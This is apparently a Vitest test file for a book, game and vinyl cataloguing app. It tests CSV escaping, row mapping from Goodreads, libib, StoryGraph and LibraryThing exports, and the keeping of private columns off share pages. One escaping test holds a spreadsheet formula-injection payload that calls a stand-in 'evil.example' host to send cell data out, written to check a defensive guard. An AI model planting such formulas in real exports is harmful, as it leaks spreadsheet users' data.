import { describe, expect, it } from 'vitest';
import type { Item } from '../src/db/schema';
import { csvEscape, csvLine, EXPORT_COLUMNS, looksLikeGoodreads, looksLikeNalandaExport, mapGoodreadsRow, mapLibibRow, mapLibraryThingRow, mapStoryGraphRow } from '../src/lib/csv';
import { toPublicItem } from '../src/lib/share';
import { bookRows, gameRows, vinylRows } from '../scripts/seed-rows.mjs';

describe('csv escaping', () => {
  it('quotes only when needed and doubles quotes', () => {
    expect(csvEscape('plain')).toBe('plain');
    expect(csvEscape('a,b')).toBe('"a,b"');
    expect(csvEscape('say "hi"')).toBe('"say ""hi"""');
    expect(csvEscape('line\nbreak')).toBe('"line\nbreak"');
    expect(csvEscape(null)).toBe('');
    expect(csvLine(['a', 'b,c'])).toBe('a,"b,c"\r\n');
  });

  it('guards a cell a spreadsheet would read as a formula with a leading quote, and a leading quote with another (§16 #91)', () => {
    const evil = '=HYPERLINK("https://evil.example/?d="&A1,"Click")';
    expect(csvEscape(evil)).toBe(`"'${evil.replaceAll('"', '""')}"`);
    expect(csvEscape('=1+1')).toBe("'=1+1");
    expect(csvEscape('+1 Forever')).toBe("'+1 Forever");
    expect(csvEscape('-')).toBe("'-");
    expect(csvEscape('@SUM(1+1)*cmd')).toBe("'@SUM(1+1)*cmd");
    expect(csvEscape('\tx')).toBe("'\tx"); // a tab needs no CSV quoting, only the guard
    expect(csvEscape("'quoted")).toBe("''quoted"); // so the import's one-quote strip gives it back
    expect(csvEscape(-1)).toBe('-1'); // a number is never a formula
    expect(csvEscape('2024-01-01')).toBe('2024-01-01');
    expect(csvEscape('plain = text')).toBe('plain = text');
  });
});

describe('libib row mapping', () => {
  const opts = { defaultType: 'book' as const, musicAsVinyl: true };

  it('knows every column the demo seed sends: a seeded book has its ISBN, and nothing falls into details', () => {
    // scripts/seed-demo.mjs posts these rows to /api/import as a libib file. A header the import didn't know was kept
    // in `details` — which share pages render: 'EAN/ISBN13' once put every book's ISBN there and left isbn13 empty.
    expect(bookRows.length + gameRows.length + vinylRows.length).toBeGreaterThan(0);
    for (const [rows, type] of [[bookRows, 'book'], [gameRows, 'boardgame'], [vinylRows, 'vinyl']] as const) {
      for (const row of rows) {
        const mapped = mapLibibRow(row, opts)!;
        expect(mapped.item.mediaType, row['Title']).toBe(type);
        expect(mapped.item.details, row['Title']).toBe('{}');
        expect(mapped.unknown, row['Title']).toBeUndefined(); // nor does a seeded row make a custom field (§16 #119)
        if (type === 'book') expect(mapped.item.isbn13, row['Title']).toMatch(/^97[89]\d{10}$/);
      }
    }
    // The old header put the ISBN in details and left isbn13 empty. Since §16 #119 the import reads it as libib's own
    // column — a header's punctuation as its spaces — and a column it really doesn't know is a private custom field, never details.
    const old = mapLibibRow({ Title: 'Piranesi', 'EAN/ISBN13': '9781635575637' }, opts)!;
    expect([old.item.isbn13, old.item.details, old.unknown]).toEqual(['9781635575637', '{}', undefined]);
  });

  it('maps the common libib columns', () => {
    const mapped = mapLibibRow(
      {
        'Title': 'The Dispossessed',
        'Creators': 'Ursula K. Le Guin',
        'EAN_ISBN13': '9780060512750',
        'Publisher': 'Harper',
        'Publish_Date': '1974',
        'Status': 'Completed',
        'Rating': '4.5',
        'Group': 'sci-fi shelf',
        'Tags': 'utopia, classics',
        'Length': '387',
        'Copies': '2',
      },
      opts,
    );
    expect(mapped).not.toBeNull();
    expect(mapped!.item.title).toBe('The Dispossessed');
    expect(mapped!.item.mediaType).toBe('book');
    expect(mapped!.item.isbn13).toBe('9780060512750');
    expect(mapped!.item.status).toBe('completed');
    expect(mapped!.item.rating).toBe(9); // 4.5 stars → 9 half-stars
    expect(mapped!.item.length).toBe(387);
    expect(mapped!.item.copies).toBe(2);
    expect(mapped!.tags).toEqual(['utopia', 'classics', 'sci-fi shelf']); // group becomes a tag
  });

  it('remaps music to vinyl when asked, keeps libib’s own catalogue columns in details', () => {
    const mapped = mapLibibRow(
      { title: 'Kind of Blue', item_type: 'music', ensemble: 'Miles Davis Sextet', status: 'not begun' },
      opts,
    );
    expect(mapped!.item.mediaType).toBe('vinyl');
    expect(mapped!.item.status).toBe('not_started');
    expect(JSON.parse(mapped!.item.details as string)).toEqual({ ensemble: 'Miles Davis Sextet' });

    const kept = mapLibibRow({ title: 'Kind of Blue', item_type: 'music' }, { ...opts, musicAsVinyl: false });
    expect(kept!.item.mediaType).toBe('music');
  });

  it('skips rows without a title and tolerates junk numbers', () => {
    expect(mapLibibRow({ creators: 'Nobody' }, opts)).toBeNull();
    const mapped = mapLibibRow({ title: 'X', rating: 'lots', length: '??', copies: '' }, opts);
    expect(mapped!.item.rating).toBeNull();
    expect(mapped!.item.length).toBeNull();
    expect(mapped!.item.copies).toBe(1);
  });

  it('keeps an explicit copies of 0 (cataloged, not owned)', () => {
    expect(mapLibibRow({ title: 'X', copies: '0' }, opts)!.item.copies).toBe(0);
  });
  it('splits a group on commas as it does tags, so the export and the next import agree on what the tags are', () => {
    const m = mapLibibRow({ title: 'X', group: 'sci-fi, classics', tags: 'utopia' }, opts)!;
    expect(m.tags).toEqual(['utopia', 'sci-fi', 'classics']);
    expect(mapLibibRow({ title: 'X', group: ' , ' }, opts)!.tags).toEqual([]);
  });
  it("dates an item from libib's `added` (§16 #90), a known column that never lands in details", () => {
    const dated = mapLibibRow({ title: 'X', added: '2021-05-03', esrb: 'E' }, opts)!;
    expect(dated.item.addedAt).toBe('2021-05-03 00:00:00');
    expect(JSON.parse(dated.item.details as string)).toEqual({ esrb: 'E' });
    const odd = mapLibibRow({ title: 'X', added: 'May 2021' }, opts)!;
    expect(odd.item).not.toHaveProperty('addedAt'); // not a date: the row is dated by its import, as before
    expect(JSON.parse(odd.item.details as string)).toEqual({});
  });
});

describe('goodreads row mapping', () => {
  // The column set a real Goodreads "Export Library" CSV produces.
  const row = {
    'Book Id': '18541',
    'Title': 'The Fifth Season (The Broken Earth, #1)',
    'Author': 'N.K. Jemisin',
    'Author l-f': 'Jemisin, N.K.',
    'Additional Authors': '',
    'ISBN': '="0316229296"',
    'ISBN13': '="9780316229296"',
    'My Rating': '5',
    'Average Rating': '4.32',
    'Publisher': 'Orbit',
    'Binding': 'Paperback',
    'Number of Pages': '512',
    'Year Published': '2015',
    'Original Publication Year': '2015',
    'Date Read': '2024/03/10',
    'Date Added': '2024/01/02',
    'Bookshelves': 'sci-fi, favorites',
    'Bookshelves with positions': 'sci-fi (#12), favorites (#3)',
    'Exclusive Shelf': 'read',
    'My Review': 'Stunning.<br/>Structurally daring.',
    'Spoiler': '',
    'Private Notes': 'lent my copy to Ana',
    'Read Count': '2',
    'Owned Copies': '0',
  };

  it('detects goodreads exports by the Exclusive Shelf column', () => {
    expect(looksLikeGoodreads(Object.keys(row))).toBe(true);
    expect(looksLikeGoodreads(['Title', 'Creators', 'EAN_ISBN13'])).toBe(false);
  });

  it('maps a full goodreads row', () => {
    const m = mapGoodreadsRow(row)!;
    expect(m.item.mediaType).toBe('book');
    expect(m.item.isbn13).toBe('9780316229296'); // ="…" guard stripped
    expect(m.item.isbn10Upc).toBe('0316229296');
    expect(m.item.rating).toBe(10); // 5 whole stars → 10 half-stars
    expect(m.item.status).toBe('completed'); // exclusive shelf "read"
    expect(m.item.completedOn).toBe('2024-03-10'); // slashes → ISO
    expect(m.item.review).toBe('Stunning.\nStructurally daring.'); // <br/> → newline
    expect(m.item.notes).toBe('lent my copy to Ana');
    expect(m.item.copies).toBe(0); // reading-log entry by default
    expect(m.item.length).toBe(512);
    expect(m.tags).toEqual(['sci-fi', 'favorites']); // exclusive shelf is not a tag
    expect(m.item.addedAt).toBe('2024-01-02 00:00:00'); // Date Added: when it joined the collection there (§16 #90)
    const details = JSON.parse(m.item.details as string);
    expect(details.goodreads_book_id).toBe('18541');
    expect(details).not.toHaveProperty('date_added'); // a real field now
    expect(details.average_rating).toBe('4.32');
    expect(details.binding).toBe('Paperback');
    expect(details).not.toHaveProperty('bookshelves_with_positions'); // duplicate, dropped
  });

  it('dates a book from Date Added only when it is a date', () => {
    expect(mapGoodreadsRow({ 'Title': 'X', 'Exclusive Shelf': 'to-read' })!.item).not.toHaveProperty('addedAt');
    const odd = mapGoodreadsRow({ 'Title': 'X', 'Exclusive Shelf': 'to-read', 'Date Added': 'last spring' })!;
    expect(odd.item).not.toHaveProperty('addedAt');
    expect(JSON.parse(odd.item.details as string)).not.toHaveProperty('date_added'); // not a date: dropped, as nothing can read it
    // a calendar date, not just four-two-two digits: 2024/13/45 dates nothing, and neither does 29 February 2023
    const impossible = mapGoodreadsRow({ 'Title': 'X', 'Exclusive Shelf': 'read', 'Date Added': '2024/13/45', 'Date Read': '2023/02/29' })!;
    expect(impossible.item).not.toHaveProperty('addedAt');
    expect(impossible.item.completedOn).toBeNull();
    expect(JSON.parse(impossible.item.details as string)).toEqual({});
    const leap = mapGoodreadsRow({ 'Title': 'X', 'Exclusive Shelf': 'read', 'Date Added': '2024/02/29', 'Date Read': '2024/02/29' })!;
    expect(leap.item).toMatchObject({ addedAt: '2024-02-29 00:00:00', completedOn: '2024-02-29' });
  });

  it('maps shelf states: to-read, currently-reading, dnf; unrated stays null', () => {
    const base = { 'Title': 'X', 'Exclusive Shelf': 'to-read', 'My Rating': '0', 'ISBN13': '=""' };
    const toRead = mapGoodreadsRow(base)!;
    expect(toRead.item.status).toBe('not_started');
    expect(toRead.item.rating).toBeNull();
    expect(toRead.item.isbn13).toBeNull(); // ="" → no ISBN
    expect(mapGoodreadsRow({ ...base, 'Exclusive Shelf': 'currently-reading' })!.item.status).toBe('in_progress');
    expect(mapGoodreadsRow({ ...base, 'Bookshelves': 'to-read, dnf' })!.item.status).toBe('abandoned');
    expect(mapGoodreadsRow({ ...base, 'Owned Copies': '1' })!.item.copies).toBe(1);
  });

  it('takes an ISBN column only as an ISBN: hyphens and spaces aside, 13 digits, or nine and a check digit — else text in details', () => {
    const isbns = (over: Record<string, string>) => {
      const m = mapGoodreadsRow({ 'Title': 'X', 'Exclusive Shelf': 'to-read', ...over })!;
      return { isbn13: m.item.isbn13, isbn10: m.item.isbn10Upc, details: JSON.parse(m.item.details as string) as Record<string, string> };
    };
    expect(isbns({ 'ISBN': '="0-316-22929-6"', 'ISBN13': '="978-0316229296"' })).toEqual({ isbn13: '9780316229296', isbn10: '0316229296', details: {} });
    expect(isbns({ 'ISBN': '="080442957x"' })).toMatchObject({ isbn10: '080442957X' });
    // junk reduced to its digits — "n/a 1" and "see note 1" both to "1" — made two rows match each other on a later batch
    expect(isbns({ 'ISBN': '="n/a 1"', 'ISBN13': '="see note 1"' })).toEqual({ isbn13: null, isbn10: null, details: { isbn: 'n/a 1', isbn13: 'see note 1' } });
    expect(isbns({ 'ISBN': '="12345"', 'ISBN13': '="9780316229296 (pbk)"' })).toEqual({ isbn13: null, isbn10: null, details: { isbn: '12345', isbn13: '9780316229296 (pbk)' } });
    expect(isbns({ 'ISBN': '=""', 'ISBN13': '' })).toEqual({ isbn13: null, isbn10: null, details: {} });
  });

  it('keeps custom exclusive shelves as tags (only the three built-ins are dropped)', () => {
    const m = mapGoodreadsRow({ 'Title': 'X', 'Exclusive Shelf': 'to-re-read', 'Bookshelves': 'sci-fi' })!;
    expect(m.item.status).toBe('not_started'); // unknown exclusive shelf → not started
    expect(m.tags).toEqual(['sci-fi', 'to-re-read']); // shelf preserved, not lost
    const dnf = mapGoodreadsRow({ 'Title': 'Y', 'Exclusive Shelf': 'dnf', 'Bookshelves': '' })!;
    expect(dnf.item.status).toBe('abandoned');
    expect(dnf.tags).toEqual(['dnf']); // status set AND shelf kept as a tag
  });
});

describe('private columns never fall into details, whatever the file (§9)', () => {
  const opts = { defaultType: 'book' as const, musicAsVinyl: true };
  // columns someone might add to a reading site's export before importing it — the page says unknown columns are kept
  const secrets = {
    'Location': 'bedroom  safe',
    'Notes': 'spare key under the mat',
    'began_on': '2024-01-02',
    'completed_on': '2024-02-03',
    'loans': '2025-01-01..@Priya',
    'purchase_price': '12.50',
    'media_condition': 'VG+',
    'added_by': 'asha',
  };
  const published = (item: Record<string, unknown>) => JSON.stringify(toPublicItem({ id: 1, libraryId: 1, ...item } as unknown as Item));

  it('a Goodreads, StoryGraph or LibraryThing row maps location and notes onto their columns and keeps the rest out', () => {
    const gr = mapGoodreadsRow({ 'Title': 'X', 'Exclusive Shelf': 'read', 'Private Notes': 'from Goodreads', 'Binding': 'Paperback', ...secrets })!;
    expect(gr.item.location).toBe('bedroom safe');
    expect(gr.item.notes).toBe('from Goodreads\n\nspare key under the mat');
    expect(JSON.parse(gr.item.details as string)).toEqual({ binding: 'Paperback' });

    const sg = mapStoryGraphRow({ 'Title': 'X', 'Read Status': 'read', 'Dates Read': '', 'Moods': 'tense', 'Contributors': 'Someone', ...secrets })!;
    expect(sg.item.location).toBe('bedroom safe');
    expect(sg.item.notes).toBe('spare key under the mat\n\nStoryGraph — moods: tense');
    expect(JSON.parse(sg.item.details as string)).toEqual({ contributors: 'Someone' });

    const lt = mapLibraryThingRow({ 'Title': 'X', 'Primary Author': 'Y', 'Entry Date': '2020-01-01', 'Comment': 'signed', 'Subjects': 'Sf', ...secrets })!;
    expect(lt.item.location).toBe('bedroom safe'); // a location column first, Other Call Number otherwise
    expect(lt.item.notes).toBe('signed\n\nspare key under the mat');
    expect(JSON.parse(lt.item.details as string)).toEqual({ subjects: 'Sf' });

    for (const m of [gr, sg, lt]) {
      const out = published(m.item);
      for (const secret of ['bedroom', 'spare key', '2024-02-03', 'Priya', '12.50', 'VG+', 'asha']) expect(out, m.item.title).not.toContain(secret);
    }
  });

  it('a Nalanda export missing its details column reads as libib, its dates on the item and nothing private in details', () => {
    const headers = EXPORT_COLUMNS.filter((c) => c !== 'details'); // deleted in a spreadsheet; every other column intact
    expect(looksLikeNalandaExport(headers)).toBe(false);
    const row: Record<string, string> = Object.fromEntries(headers.map((h) => [h, '']));
    Object.assign(row, {
      title: 'Kindred',
      media_type: 'book',
      status: 'completed',
      began_on: '2024-01-02',
      completed_on: '2024-02-03',
      location: 'Study',
      notes: 'private',
      reads: 'completed:2024-01-02..2024-02-03@asha',
      loans: '2025-01-01..@Priya',
      added_by: 'asha',
      purchase_price: '12.50',
      purchase_currency: 'INR',
    });
    const m = mapLibibRow(row, opts)!;
    expect(m.item).toMatchObject({ beganOn: '2024-01-02', completedOn: '2024-02-03', location: 'Study', notes: 'private', purchasePrice: 1250, purchaseCurrency: 'INR' });
    expect(JSON.parse(m.item.details as string)).toEqual({});
    const out = published(m.item);
    for (const secret of ['2024-02-03', 'Study', 'private', 'Priya', 'asha', '12.50']) expect(out).not.toContain(secret);
  });
});
